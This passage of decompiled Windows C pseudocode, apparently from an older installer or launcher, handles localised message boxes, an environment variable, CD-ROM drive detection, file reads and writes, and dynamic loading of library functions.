                           in_stack_0000000c,(uint *)in_stack_00000010,local_10,local_c,0x42cb28);
      FUN_0040bba0((char *)&local_10);
      FUN_0040a550(local_10,local_c,&DAT_00428674);
      FUN_0040a550(local_10,local_c,(byte *)s__txt2_0042866c);
      uVar8 = (undefined1 *)0xfffffff3 < &stack0x0000aec6;
      WaitForSingleObject(DAT_0042cb28,0xffffffff);
      CloseHandle(DAT_0042cb28);
      CloseHandle(DAT_0042cb2c);
    }
    if ((bool)uVar8) goto LAB_0040b037_1;
    bVar7 = false;
    while (!bVar7) {
LAB_0040b037_1:
      bVar7 = true;
    }
    return iVar6;
  }
  FUN_0040b480((LPCSTR)0x4,(LPCSTR)0x7,0x10);
  return 0;
}



void __cdecl FUN_0040b420(undefined4 param_1)

{
  DAT_0042cfb0 = param_1;
  return;
}



int __cdecl FUN_0040b430(ushort param_1,int param_2)

{
  uint uVar1;
  int *piVar2;
  ushort *puVar3;
  
  puVar3 = &DAT_00428a80;
  do {
    if (((param_1 ^ *puVar3) & 0x3ff) == 0) {
      piVar2 = *(int **)(puVar3 + 2);
      uVar1 = 0;
      do {
        if (*piVar2 == param_2) {
          return piVar2[2];
        }
        uVar1 = uVar1 + 1;
        piVar2 = piVar2 + 3;
      } while (uVar1 < 0xb);
    }
    puVar3 = puVar3 + 4;
  } while (puVar3 < s_Windows_NT_no_admite_este_produc_00428aa8);
  return 0;
}



void __cdecl FUN_0040b480(LPCSTR param_1,LPCSTR param_2,UINT param_3)

{
  LCID LVar1;
  LPCSTR lpCaption;
  LPCSTR lpText;
  
  LVar1 = GetSystemDefaultLCID();
  lpCaption = (LPCSTR)0x0;
  if ((LPCSTR)0xb < param_1) {
    lpCaption = param_1;
  }
  if (lpCaption == (LPCSTR)0x0) {
    lpCaption = (LPCSTR)FUN_0040a130(DAT_0042cfb0,LVar1,(int)param_1,0);
    if (lpCaption == (LPCSTR)0x0) {
      lpCaption = (LPCSTR)FUN_0040a130(DAT_0042cfb0,LVar1,(int)param_1,1);
      if (lpCaption == (LPCSTR)0x0) {
        lpCaption = (LPCSTR)FUN_0040a130(DAT_0042cfb0,*(uint *)(DAT_0042cfb0 + 0x14),(int)param_1,1)
        ;
        if (lpCaption == (LPCSTR)0x0) {
          lpCaption = (LPCSTR)FUN_0040b430(9,(int)param_1);
        }
      }
    }
  }
  lpText = (LPCSTR)0x0;
  if ((LPCSTR)0xb < param_2) {
    lpText = param_2;
  }
  if (lpText == (LPCSTR)0x0) {
    lpText = (LPCSTR)FUN_0040a130(DAT_0042cfb0,LVar1,(int)param_2,0);
    if (lpText == (LPCSTR)0x0) {
      lpText = (LPCSTR)FUN_0040a130(DAT_0042cfb0,LVar1,(int)param_2,1);
      if (lpText == (LPCSTR)0x0) {
        lpText = (LPCSTR)FUN_0040a130(DAT_0042cfb0,*(uint *)(DAT_0042cfb0 + 0x14),(int)param_2,1);
        if (lpText == (LPCSTR)0x0) {
          lpText = (LPCSTR)FUN_0040b430(9,(int)param_2);
        }
      }
    }
  }
  MessageBoxA((HWND)0x0,lpText,lpCaption,param_3);
  return;
}



uint __cdecl FUN_0040b580(char *param_1)

{
  char cVar1;
  uint in_EAX;
  DWORD DVar2;
  LPSTR lpBuffer;
  BOOL BVar3;
  undefined2 extraout_var;
  int iVar4;
  uint uVar5;
  uint uVar6;
  char *pcVar7;
  char *pcVar8;
  LPSTR pCVar9;
  CHAR local_1;
  
  if (param_1 == (char *)0x0) {
    return in_EAX & 0xffff0000;
  }
  iVar4 = -1;
  pcVar8 = param_1;
  do {
    if (iVar4 == 0) break;
    iVar4 = iVar4 + -1;
    cVar1 = *pcVar8;
    pcVar8 = pcVar8 + 1;
  } while (cVar1 != '\0');
  if (iVar4 == -2) {
    return 0;
  }
  DVar2 = GetEnvironmentVariableA((LPCSTR)&lpName_00429318,&local_1,1);
  uVar5 = 0xffffffff;
  pcVar8 = param_1;
  do {
    if (uVar5 == 0) break;
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar8;
    pcVar8 = pcVar8 + 1;
  } while (cVar1 != '\0');
  uVar5 = ~uVar5 + DVar2;
  if (uVar5 == 0) {
    return 0;
  }
  if (0x8000 < uVar5) {
    return 0;
  }
  lpBuffer = (LPSTR)FUN_0040f650(uVar5);
  if (lpBuffer == (LPSTR)0x0) {
    return 0;
  }
  pCVar9 = lpBuffer;
  for (uVar6 = uVar5 >> 2; uVar6 != 0; uVar6 = uVar6 - 1) {
    pCVar9[0] = '\0';
    pCVar9[1] = '\0';
    pCVar9[2] = '\0';
    pCVar9[3] = '\0';
    pCVar9 = pCVar9 + 4;
  }
  for (uVar6 = uVar5 & 3; uVar6 != 0; uVar6 = uVar6 - 1) {
    *pCVar9 = '\0';
    pCVar9 = pCVar9 + 1;
  }
  GetEnvironmentVariableA((LPCSTR)&lpName_00429318,lpBuffer,uVar5);
  if (DAT_0042cfb4 != (undefined *)0x0) {
    FUN_0040f5e0(DAT_0042cfb4);
  }
  uVar5 = DVar2 + 1;
  DAT_0042cfb4 = (char *)FUN_0040f650(uVar5);
  if (DAT_0042cfb4 == (char *)0x0) {
    uVar5 = FUN_0040f5e0(lpBuffer);
    return uVar5 & 0xffff0000;
  }
  pcVar8 = DAT_0042cfb4;
  for (uVar6 = uVar5 >> 2; uVar6 != 0; uVar6 = uVar6 - 1) {
    pcVar8[0] = '\0';
    pcVar8[1] = '\0';
    pcVar8[2] = '\0';
    pcVar8[3] = '\0';
    pcVar8 = pcVar8 + 4;
  }
  for (uVar5 = uVar5 & 3; uVar5 != 0; uVar5 = uVar5 - 1) {
    *pcVar8 = '\0';
    pcVar8 = pcVar8 + 1;
  }
  if (DVar2 != 0) {
    uVar5 = 0xffffffff;
    pCVar9 = lpBuffer;
    do {
      pcVar8 = pCVar9;
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      pcVar8 = pCVar9 + 1;
      cVar1 = *pCVar9;
      pCVar9 = pcVar8;
    } while (cVar1 != '\0');
    uVar5 = ~uVar5;
    pcVar8 = pcVar8 + -uVar5;
    pcVar7 = DAT_0042cfb4;
    for (uVar6 = uVar5 >> 2; uVar6 != 0; uVar6 = uVar6 - 1) {
      *(undefined4 *)pcVar7 = *(undefined4 *)pcVar8;
      pcVar8 = pcVar8 + 4;
      pcVar7 = pcVar7 + 4;
    }
    for (uVar5 = uVar5 & 3; uVar5 != 0; uVar5 = uVar5 - 1) {
      *pcVar7 = *pcVar8;
      pcVar8 = pcVar8 + 1;
      pcVar7 = pcVar7 + 1;
    }
    uVar5 = 0xffffffff;
    pcVar8 = &DAT_00429314;
    do {
      pcVar7 = pcVar8;
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      pcVar7 = pcVar8 + 1;
      cVar1 = *pcVar8;
      pcVar8 = pcVar7;
    } while (cVar1 != '\0');
    uVar5 = ~uVar5;
    iVar4 = -1;
    pCVar9 = lpBuffer;
    do {
      pcVar8 = pCVar9;
      if (iVar4 == 0) break;
      iVar4 = iVar4 + -1;
      pcVar8 = pCVar9 + 1;
      cVar1 = *pCVar9;
      pCVar9 = pcVar8;
    } while (cVar1 != '\0');
    pcVar7 = pcVar7 + -uVar5;
    pcVar8 = pcVar8 + -1;
    for (uVar6 = uVar5 >> 2; uVar6 != 0; uVar6 = uVar6 - 1) {
      *(undefined4 *)pcVar8 = *(undefined4 *)pcVar7;
      pcVar7 = pcVar7 + 4;
      pcVar8 = pcVar8 + 4;
    }
    for (uVar5 = uVar5 & 3; uVar5 != 0; uVar5 = uVar5 - 1) {
      *pcVar8 = *pcVar7;
      pcVar7 = pcVar7 + 1;
      pcVar8 = pcVar8 + 1;
    }
  }
  uVar5 = 0xffffffff;
  do {
    pcVar8 = param_1;
    if (uVar5 == 0) break;
    uVar5 = uVar5 - 1;
    pcVar8 = param_1 + 1;
    cVar1 = *param_1;
    param_1 = pcVar8;
  } while (cVar1 != '\0');
  uVar5 = ~uVar5;
  iVar4 = -1;
  pCVar9 = lpBuffer;
  do {
    pcVar7 = pCVar9;
    if (iVar4 == 0) break;
    iVar4 = iVar4 + -1;
    pcVar7 = pCVar9 + 1;
    cVar1 = *pCVar9;
    pCVar9 = pcVar7;
  } while (cVar1 != '\0');
  pcVar8 = pcVar8 + -uVar5;
  pcVar7 = pcVar7 + -1;
  for (uVar6 = uVar5 >> 2; uVar6 != 0; uVar6 = uVar6 - 1) {
    *(undefined4 *)pcVar7 = *(undefined4 *)pcVar8;
    pcVar8 = pcVar8 + 4;
    pcVar7 = pcVar7 + 4;
  }
  for (uVar5 = uVar5 & 3; uVar5 != 0; uVar5 = uVar5 - 1) {
    *pcVar7 = *pcVar8;
    pcVar8 = pcVar8 + 1;
    pcVar7 = pcVar7 + 1;
  }
  BVar3 = SetEnvironmentVariableA((LPCSTR)&lpName_00429318,lpBuffer);
  FUN_0040f5e0(lpBuffer);
  return CONCAT22(extraout_var,(short)BVar3);
}



BOOL FUN_0040b710(void)

{
  BOOL BVar1;
  
  BVar1 = 1;
  if (DAT_0042cfb4 != (LPCSTR)0x0) {
    BVar1 = SetEnvironmentVariableA((LPCSTR)&lpName_00429318,DAT_0042cfb4);
  }
  return BVar1;
}



void FUN_0040b730(void)

{
  DAT_0042dc00 = 0;
  return;
}



undefined4 __cdecl FUN_0040b740(char *param_1)

{
  char cVar1;
  uint uVar2;
  char *pcVar3;
  uint uVar4;
  char *pcVar5;
  char *pcVar6;
  
  uVar2 = DAT_0042dc00 + 1;
  if (uVar2 < 0x14) {
    uVar2 = 0xffffffff;
    pcVar3 = param_1;
    do {
      if (uVar2 == 0) break;
      uVar2 = uVar2 - 1;
      cVar1 = *pcVar3;
      pcVar3 = pcVar3 + 1;
    } while (cVar1 != '\0');
    pcVar3 = (char *)FUN_0040f650(~uVar2);
    if (pcVar3 == (char *)0x0) {
      return 0;
    }
    uVar2 = 0xffffffff;
    do {
      pcVar5 = param_1;
      if (uVar2 == 0) break;
      uVar2 = uVar2 - 1;
      pcVar5 = param_1 + 1;
      cVar1 = *param_1;
      param_1 = pcVar5;
    } while (cVar1 != '\0');
    uVar2 = ~uVar2;
    pcVar5 = pcVar5 + -uVar2;
    pcVar6 = pcVar3;
    for (uVar4 = uVar2 >> 2; uVar4 != 0; uVar4 = uVar4 - 1) {
      *(undefined4 *)pcVar6 = *(undefined4 *)pcVar5;
      pcVar5 = pcVar5 + 4;
      pcVar6 = pcVar6 + 4;
    }
    for (uVar2 = uVar2 & 3; uVar2 != 0; uVar2 = uVar2 - 1) {
      *pcVar6 = *pcVar5;
      pcVar5 = pcVar5 + 1;
      pcVar6 = pcVar6 + 1;
    }
    (&DAT_0042dc04)[DAT_0042dc00] = pcVar3;
    uVar2 = DAT_0042dc00 + 1;
    DAT_0042dc00 = uVar2;
  }
  return CONCAT22((short)(uVar2 >> 0x10),1);
}



void __cdecl FUN_0040b7b0(byte *param_1)

{
  UINT UVar1;
  byte local_104 [260];
  
  GetModuleFileNameA((HMODULE)0x0,(LPSTR)local_104,0x104);
  UVar1 = GetDriveTypeA((LPCSTR)local_104);
  if (UVar1 == 5) {
    FUN_0040ba40(local_104,(char *)param_1);
    return;
  }
  FUN_0040b810(local_104,param_1);
  return;
}



uint __cdecl FUN_0040b810(byte *param_1,byte *param_2)

{
  byte bVar1;
  int iVar2;
  uint uVar3;
  DWORD DVar4;
  uint uVar5;
  int iVar6;
  byte *pbVar7;
  byte *pbVar8;
  byte local_308 [4];
  byte local_304 [260];
  byte local_200 [256];
  byte local_100 [256];
  
  FUN_00410700(param_1,local_308,local_100,(byte *)0x0,(byte *)0x0);
  FUN_004108a0(local_304,local_308,local_100,(byte *)0x0,(byte *)0x0);
  uVar3 = FUN_0040b970(local_304);
  if ((short)uVar3 == 0) {
    DVar4 = GetLogicalDriveStringsA(0x100,(LPSTR)local_200);
    iVar6 = 0;
    if (local_200[0] == 0) {
      return DVar4 & 0xffff0000;
    }
    do {
      pbVar7 = local_200 + iVar6;
      uVar3 = GetDriveTypeA((LPCSTR)pbVar7);
      if (uVar3 == 5) {
        FUN_004108a0(local_304,pbVar7,&DAT_00428110,(byte *)0x0,(byte *)0x0);
        uVar3 = FUN_0040b970(local_304);
        if ((short)uVar3 != 0) {
          uVar3 = 0xffffffff;
          pbVar7 = local_304;
          goto code_r0x0040b933;
        }
      }
      bVar1 = *pbVar7;
      while (bVar1 != 0) {
        bVar1 = local_200[iVar6 + 1];
        uVar3 = CONCAT31((int3)(uVar3 >> 8),bVar1);
        iVar6 = iVar6 + 1;
      }
      iVar2 = iVar6 + 1;
      iVar6 = iVar6 + 1;
      if (local_200[iVar2] == 0) {
        return uVar3 & 0xffff0000;
      }
    } while( true );
  }
  uVar3 = 0xffffffff;
  pbVar7 = local_304;
  do {
    pbVar8 = pbVar7;
    if (uVar3 == 0) break;
    uVar3 = uVar3 - 1;
    pbVar8 = pbVar7 + 1;
    bVar1 = *pbVar7;
    pbVar7 = pbVar8;
  } while (bVar1 != 0);
  uVar3 = ~uVar3;
  pbVar7 = pbVar8 + -uVar3;
  for (uVar5 = uVar3 >> 2; uVar5 != 0; uVar5 = uVar5 - 1) {
    *(undefined4 *)param_2 = *(undefined4 *)pbVar7;
    pbVar7 = pbVar7 + 4;
    param_2 = param_2 + 4;
  }
  for (uVar3 = uVar3 & 3; uVar3 != 0; uVar3 = uVar3 - 1) {
    *param_2 = *pbVar7;
    pbVar7 = pbVar7 + 1;
    param_2 = param_2 + 1;
  }
  return 1;
  while( true ) {
    uVar3 = uVar3 - 1;
    pbVar8 = pbVar7 + 1;
    bVar1 = *pbVar7;
    pbVar7 = pbVar8;
    if (bVar1 == 0) break;
code_r0x0040b933:
    pbVar8 = pbVar7;
    if (uVar3 == 0) break;
  }
  uVar3 = ~uVar3;
  pbVar7 = pbVar8 + -uVar3;
  for (uVar5 = uVar3 >> 2; uVar5 != 0; uVar5 = uVar5 - 1) {
    *(undefined4 *)param_2 = *(undefined4 *)pbVar7;
    pbVar7 = pbVar7 + 4;
    param_2 = param_2 + 4;
  }
  for (uVar5 = uVar3 & 3; uVar5 != 0; uVar5 = uVar5 - 1) {
    *param_2 = *pbVar7;
    pbVar7 = pbVar7 + 1;
    param_2 = param_2 + 1;
  }
  return CONCAT22((short)(uVar3 >> 0x10),1);
}



uint __cdecl FUN_0040b970(byte *param_1)

{
  uint uVar1;
  undefined4 *puVar2;
  undefined4 unaff_EDI;
  uint uVar3;
  byte local_408 [4];
  byte local_404 [256];
  byte local_304 [256];
  byte local_204 [256];
  byte local_104 [260];
  
  FUN_00410700(param_1,local_408,local_304,(byte *)0x0,(byte *)0x0);
  uVar3 = 0;
  uVar1 = 0;
  if (DAT_0042dc00 != 0) {
    puVar2 = &DAT_0042dc04;
    while( true ) {
      FUN_00410700((byte *)*puVar2,(byte *)0x0,(byte *)0x0,local_404,local_204);
      FUN_004108a0(local_104,local_408,local_304,local_404,local_204);
      uVar1 = FUN_00410a40((LPCSTR)local_104,0,unaff_EDI);
      if (uVar1 == 0xffffffff) break;
      FUN_00410940(uVar1);
      uVar3 = uVar3 + 1;
      puVar2 = puVar2 + 1;
      if (DAT_0042dc00 <= uVar3) {
        return DAT_0042dc00;
      }
    }
    uVar1 = 0xffff0000;
  }
  return uVar1;
}



uint __cdecl FUN_0040ba40(byte *param_1,char *param_2)

{
  char cVar1;
  uint uVar2;
  uint uVar3;
  char *pcVar4;
  byte *pbVar5;
  byte local_104 [260];
  
  FUN_004108a0(local_104,param_1,&DAT_00428110,(byte *)0x0,(byte *)0x0);
  uVar2 = FUN_0040b970(local_104);
  if ((short)uVar2 == 0) {
    return uVar2 & 0xffff0000;
  }
  uVar2 = 0xffffffff;
  pbVar5 = local_104;
  do {
    pcVar4 = (char *)pbVar5;
    if (uVar2 == 0) break;
    uVar2 = uVar2 - 1;
    pcVar4 = (char *)(pbVar5 + 1);
    cVar1 = *pbVar5;
    pbVar5 = (byte *)pcVar4;
  } while (cVar1 != '\0');
  uVar2 = ~uVar2;
  pcVar4 = pcVar4 + -uVar2;
  for (uVar3 = uVar2 >> 2; uVar3 != 0; uVar3 = uVar3 - 1) {
    *(undefined4 *)param_2 = *(undefined4 *)pcVar4;
    pcVar4 = pcVar4 + 4;
    param_2 = param_2 + 4;
  }
  for (uVar3 = uVar2 & 3; uVar3 != 0; uVar3 = uVar3 - 1) {
    *param_2 = *pcVar4;
    pcVar4 = pcVar4 + 1;
    param_2 = param_2 + 1;
  }
  return CONCAT22((short)(uVar2 >> 0x10),1);
}



bool __cdecl FUN_0040bae0(char *param_1,short param_2)

{
  uint *puVar1;
  short *psVar2;
  
  psVar2 = FUN_0040be80(param_1,param_2);
  if (psVar2 != (short *)0x0) {
    FUN_0041aac0((undefined4 *)param_1,(undefined4 *)(psVar2 + 0x1c));
    puVar1 = (uint *)(psVar2 + 2);
    FUN_0040cd20((char *)puVar1,*(char **)(psVar2 + 0x4c),*(uint *)(psVar2 + 0x4e));
    FUN_0040cb10(puVar1,*(uint **)(psVar2 + 0x20),*(uint *)(psVar2 + 0x22));
    FUN_0040c910((char *)puVar1,*(char **)(psVar2 + 0x24),*(uint *)(psVar2 + 0x26));
    FUN_0040c780((char *)puVar1,*(char **)(psVar2 + 0x1c),*(uint *)(psVar2 + 0x1e));
    FUN_0040c590((char *)puVar1,*(char **)(psVar2 + 0x40),*(uint *)(psVar2 + 0x42));
    FUN_0040c500(param_1);
    FUN_0040c470(param_1);
    FUN_0040c3e0(param_1);
  }
  return psVar2 != (short *)0x0;
}



void __cdecl FUN_0040bba0(char *param_1)

{
  short *psVar1;
  
  psVar1 = FUN_0040bf00(param_1);
  if (psVar1 != (short *)0x0) {
    FUN_0040d320((undefined4 *)(psVar1 + 8));
    FUN_0040cf90((undefined4 *)(psVar1 + 8));
    if (*(undefined **)(psVar1 + 0x5c) != (undefined *)0x0) {
      FUN_0040f5e0(*(undefined **)(psVar1 + 0x5c));
    }
    *psVar1 = 0;
  }
  return;
}



short __cdecl FUN_0040bbf0(char *param_1)

{
  short *psVar1;
  
  psVar1 = FUN_0040bf00(param_1);
  if (psVar1 != (short *)0x0) {
    return psVar1[6];
  }
  return 0;
}



void __cdecl FUN_0040bc10(char *param_1,uint param_2,int param_3,uint param_4)

{
  int *piVar1;
  short *psVar2;
  undefined4 uVar3;
  
  psVar2 = FUN_0040bf00(param_1);
  if (psVar2 != (short *)0x0) {
    piVar1 = *(int **)(psVar2 + param_4 * 2 + 8);
    FUN_0040d720(piVar1,param_2);
    uVar3 = FUN_0040d050(piVar1,param_2,param_3,param_4);
    if ((short)uVar3 == 0) {
      uVar3 = FUN_0040d080(piVar1,param_2,param_3,param_4);
      if ((short)uVar3 == 0) {
        FUN_0040d0e0(piVar1,param_2,param_3,param_4);
      }
    }
  }
  return;
}



uint __cdecl FUN_0040bc80(char *param_1,uint *param_2,uint *param_3,uint param_4,short param_5)

{
  uint uVar1;
  uint in_EAX;
  short *psVar2;
  uint uVar3;
  
  if (((param_2 != (uint *)0x0) && (param_3 != (uint *)0x0)) &&
     (in_EAX = *param_2, in_EAX < *param_3)) {
    psVar2 = FUN_0040bf00(param_1);
    in_EAX = 0;
    if (psVar2 != (short *)0x0) {
      uVar3 = *param_2;
      uVar1 = *param_3;
      if ((uVar3 != 0) && ((uVar3 & 0xfff) == 0)) {
        uVar3 = uVar3 - 1;
      }
      if (((uVar3 < *(uint *)(psVar2 + 0x18)) || (*(uint *)(psVar2 + 0x1a) < uVar1)) ||
         (((uVar3 ^ *(uint *)(psVar2 + 0x18)) & 0xfffff000) != 0)) {
        if (DAT_0042d3c0 != 0) {
          if (param_5 == 0) {
            FUN_0040d870((char *)(psVar2 + 2));
          }
          else {
            FUN_0040d880((char *)(psVar2 + 2),uVar3,uVar1);
          }
          DAT_0042d3c0 = 0;
        }
        if (param_5 != 0) {
          FUN_0040d760((char *)(psVar2 + 2),*(uint *)(psVar2 + 0x30),*(uint *)(psVar2 + 0x32),uVar3,
                       uVar1,1);
          DAT_0042d3c0 = 1;
        }
        *(uint *)(psVar2 + 0x18) = uVar3;
        *(uint *)(psVar2 + 0x1a) = uVar1;
      }
      uVar3 = FUN_0040d680((undefined4 *)(psVar2 + 8),param_2,param_3,param_4);
      return uVar3;
    }
  }
  return in_EAX & 0xffff0000;
}



void __cdecl FUN_0040bd80(char *param_1,int param_2)

{
  short *psVar1;
  
  psVar1 = FUN_0040bf00(param_1);
  if (psVar1 != (short *)0x0) {
    FUN_0040d2f0(*(int **)(psVar1 + param_2 * 2 + 8));
  }
  return;
}



void __cdecl FUN_0040bdb0(char *param_1,int param_2,uint param_3,uint param_4)

{
  short *psVar1;
  
  psVar1 = FUN_0040bf00(param_1);
  if (psVar1 != (short *)0x0) {
    FUN_0040d360(*(int **)(psVar1 + param_2 * 2 + 8),param_3,param_4);
  }
  return;
}



undefined4 __cdecl FUN_0040bde0(char *param_1)

{
  short *psVar1;
  
  psVar1 = FUN_0040bf00(param_1);
  if (psVar1 != (short *)0x0) {
    return *(undefined4 *)(psVar1 + 0x5c);
  }
  return 0;
}



undefined4 __cdecl FUN_0040be00(char *param_1,undefined4 param_2)

{
  short *psVar1;
  
  psVar1 = FUN_0040bf00(param_1);
  if (psVar1 != (short *)0x0) {
    *(undefined4 *)(psVar1 + 0x5c) = param_2;
    return CONCAT22((short)((uint)psVar1 >> 0x10),1);
  }
  return 0;
}



undefined4 __cdecl FUN_0040be30(char *param_1)

{
  short *psVar1;
  
  psVar1 = FUN_0040bf00(param_1);
  if (psVar1 != (short *)0x0) {
    return *(undefined4 *)(psVar1 + 0x5e);
  }
  return 0;
}



undefined4 __cdecl FUN_0040be50(char *param_1,undefined4 param_2)

{
  short *psVar1;
  
  psVar1 = FUN_0040bf00(param_1);
  if (psVar1 != (short *)0x0) {
    *(undefined4 *)(psVar1 + 0x5e) = param_2;
    return CONCAT22((short)((uint)psVar1 >> 0x10),1);
  }
  return 0;
}



short * __cdecl FUN_0040be80(char *param_1,short param_2)

{
  short *psVar1;
  undefined4 uVar2;
  int iVar3;
  short *psVar4;
  
  psVar1 = FUN_0040bf00(param_1);
  if (psVar1 != (short *)0x0) {
    return psVar1;
  }
  psVar1 = &DAT_0042d000;
  while (*psVar1 != 0) {
    psVar1 = psVar1 + 0x60;
    if ((short *)0x42d3bf < psVar1) {
      return (short *)0x0;
    }
  }
  psVar4 = psVar1;
  for (iVar3 = 0x30; iVar3 != 0; iVar3 = iVar3 + -1) {
    psVar4[0] = 0;
    psVar4[1] = 0;
    psVar4 = psVar4 + 2;
  }
  *psVar1 = 1;
  *(undefined4 *)(psVar1 + 2) = *(undefined4 *)param_1;
  *(undefined4 *)(psVar1 + 4) = *(undefined4 *)(param_1 + 4);
  psVar1[6] = param_2;
  uVar2 = FUN_0040cf00((undefined4 *)(psVar1 + 8));
  if ((short)uVar2 == 0) {
    *psVar1 = 0;
    return (short *)0x0;
  }
  return psVar1;
}



short * __cdecl FUN_0040bf00(char *param_1)

{
  short *psVar1;
  int iVar2;
  short *psVar3;
  char *pcVar4;
  bool bVar5;
  
  psVar1 = &DAT_0042d000;
  do {
    if (*psVar1 == 1) {
      iVar2 = 8;
      bVar5 = true;
      psVar3 = psVar1 + 2;
      pcVar4 = param_1;
      do {
        if (iVar2 == 0) break;
        iVar2 = iVar2 + -1;
        bVar5 = (char)*psVar3 == *pcVar4;
        psVar3 = (short *)((int)psVar3 + 1);
        pcVar4 = pcVar4 + 1;
      } while (bVar5);
      if (bVar5) {
        return psVar1;
      }
    }
    psVar1 = psVar1 + 0x60;
    if (&DAT_0042d3c0 <= psVar1) {
      return (short *)0x0;
    }
  } while( true );
}



void __cdecl FUN_0040bf40(undefined4 param_1)

{
  DAT_00429448 = param_1;
  return;
}



undefined4 __cdecl FUN_0040bf50(undefined4 *param_1,DWORD param_2,DWORD param_3,LPVOID param_4)

{
  DWORD DVar1;
  uint uVar2;
  
  uVar2 = DAT_00429448;
  if (DAT_00429448 == 0x65) {
    uVar2 = SetFilePointer((HANDLE)*param_1,param_2,(PLONG)0x0,0);
    DVar1 = param_3;
    if (uVar2 != 0xffffffff) {
      uVar2 = ReadFile((HANDLE)*param_1,param_4,param_3,&param_2,(LPOVERLAPPED)0x0);
      if (((short)uVar2 != 0) && (param_2 == DVar1)) {
        return CONCAT22((short)(uVar2 >> 0x10),1);
      }
    }
  }
  return uVar2 & 0xffff0000;
}



undefined4 __cdecl FUN_0040bfb0(undefined4 *param_1,DWORD param_2,DWORD param_3,LPCVOID param_4)

{
  DWORD DVar1;
  uint uVar2;
  
  uVar2 = DAT_00429448;
  if (DAT_00429448 == 0x65) {
    uVar2 = SetFilePointer((HANDLE)*param_1,param_2,(PLONG)0x0,0);
    DVar1 = param_3;
    if (uVar2 != 0xffffffff) {
      uVar2 = WriteFile((HANDLE)*param_1,param_4,param_3,&param_2,(LPOVERLAPPED)0x0);
      if (((short)uVar2 != 0) && (param_2 == DVar1)) {
        return CONCAT22((short)(uVar2 >> 0x10),1);
      }
    }
  }
  return uVar2 & 0xffff0000;
}



uint __cdecl FUN_0040c010(undefined4 *param_1,int param_2,uint param_3,undefined4 *param_4)

{
  int iVar1;
  DWORD DVar2;
  uint uVar3;
  undefined4 *puVar4;
  uint unaff_EDI;
  
  uVar3 = param_3;
  if (DAT_00429448 == 0x67) {
    puVar4 = (undefined4 *)(param_1[1] + param_2);
    for (uVar3 = param_3 >> 2; uVar3 != 0; uVar3 = uVar3 - 1) {
      *param_4 = *puVar4;
      puVar4 = puVar4 + 1;
      param_4 = param_4 + 1;
    }
    for (uVar3 = param_3 & 3; uVar3 != 0; uVar3 = uVar3 - 1) {
      *(undefined1 *)param_4 = *(undefined1 *)puVar4;
      puVar4 = (undefined4 *)((int)puVar4 + 1);
      param_4 = (undefined4 *)((int)param_4 + 1);
    }
    return CONCAT22((short)((uint)param_1 >> 0x10),1);
  }
  if (DAT_00429448 != 0x66) {
    return DAT_00429448 & 0xffff0000;
  }
  iVar1 = (*DAT_0042d3cc)(*param_1,param_1[1] + param_2,param_4,param_3,&param_3);
  if ((iVar1 == 0) || (unaff_EDI != uVar3)) {
    if (iVar1 == 0) {
      if (unaff_EDI == uVar3) {
        DVar2 = GetLastError();
        return DVar2 & 0xffff0000;
      }
      if (unaff_EDI != uVar3) {
        DVar2 = GetLastError();
        return DVar2 & 0xffff0000;
      }
    }
    else if (unaff_EDI != uVar3) {
      DVar2 = GetLastError();
      return DVar2 & 0xffff0000;
    }
  }
  return CONCAT22((short)((uint)iVar1 >> 0x10),1);
}



undefined4 __cdecl FUN_0040c0d0(undefined4 *param_1,int param_2,uint param_3,undefined4 param_4)

{
  uint uVar1;
  uint in_EAX;
  int iVar2;
  uint uVar3;
  undefined4 unaff_EBX;
  undefined4 *puVar4;
  uint unaff_EDI;
  undefined4 *puVar5;
  undefined4 *unaff_retaddr;
  
  uVar1 = param_3;
  if ((DAT_00429448 != 0x67) && (DAT_00429448 != 0x66)) {
LAB_0040c171:
    return in_EAX & 0xffff0000;
  }
  puVar4 = (undefined4 *)(param_1[1] + param_2);
  if (DAT_00429448 == 0x67) {
    iVar2 = (*DAT_0042d3c4)(puVar4,param_3,4,&param_3);
    in_EAX = 0;
    if (iVar2 == 0) goto LAB_0040c171;
    puVar5 = puVar4;
    for (uVar3 = uVar1 >> 2; uVar3 != 0; uVar3 = uVar3 - 1) {
      *puVar5 = *unaff_retaddr;
      unaff_retaddr = unaff_retaddr + 1;
      puVar5 = puVar5 + 1;
    }
    for (uVar3 = uVar1 & 3; uVar3 != 0; uVar3 = uVar3 - 1) {
      *(undefined1 *)puVar5 = *(undefined1 *)unaff_retaddr;
      unaff_retaddr = (undefined4 *)((int)unaff_retaddr + 1);
      puVar5 = (undefined4 *)((int)puVar5 + 1);
    }
    in_EAX = (*DAT_0042d3c4)(puVar4,uVar1,unaff_EBX,&stack0xfffffff8);
    if (in_EAX == 0) {
      return 0;
    }
  }
  else {
    in_EAX = (*DAT_0042d3c8)(*param_1,puVar4,param_4,param_3,&param_1);
    if ((in_EAX == 0) || (unaff_EDI != uVar1)) goto LAB_0040c171;
  }
  return CONCAT22((short)(in_EAX >> 0x10),1);
}



uint __cdecl FUN_0040c180(undefined4 *param_1,DWORD param_2,uint param_3,undefined4 *param_4)

{
  ushort uVar1;
  uint in_EAX;
  undefined2 extraout_var;
  undefined4 uVar2;
  
  if (DAT_00429448 == 100) {
    return in_EAX & 0xffff0000;
  }
  if (DAT_0042d3d0 != 1) {
    uVar1 = FUN_0040c1f0();
    if (uVar1 == 0) {
      return CONCAT22(extraout_var,uVar1);
    }
  }
  if (DAT_00429448 != 0x65) {
    uVar2 = FUN_0040c010(param_1,param_2,param_3,param_4);
    return uVar2;
  }
  uVar2 = FUN_0040bf50(param_1,param_2,param_3,param_4);
  return uVar2;
}



ushort FUN_0040c1f0(void)

{
  HMODULE pHVar1;
  ushort uVar2;
  
  if (DAT_0042d3d0 == 1) {
    return 1;
  }
  pHVar1 = FUN_0040c270(&DAT_00429450);
  if (pHVar1 != (HMODULE)0x0) {
    DAT_0042d3cc = FUN_0040c330(pHVar1,&DAT_00429460);
    uVar2 = (ushort)(DAT_0042d3cc != (FARPROC)0x0);
    DAT_0042d3c8 = FUN_0040c330(pHVar1,&DAT_00429478);
    if (DAT_0042d3c8 == (FARPROC)0x0) {
      uVar2 = 0;
    }
    DAT_0042d3c4 = FUN_0040c330(pHVar1,&DAT_00429490);
    if (DAT_0042d3c4 != (FARPROC)0x0) {
      DAT_0042d3d0 = uVar2;
      return uVar2;
    }
  }
  DAT_0042d3d0 = 0;
  return 0;
}



HMODULE __cdecl FUN_0040c270(char *param_1)

{
  char *lpLibFileName;
  HMODULE pHVar1;
  
  pHVar1 = (HMODULE)0x0;
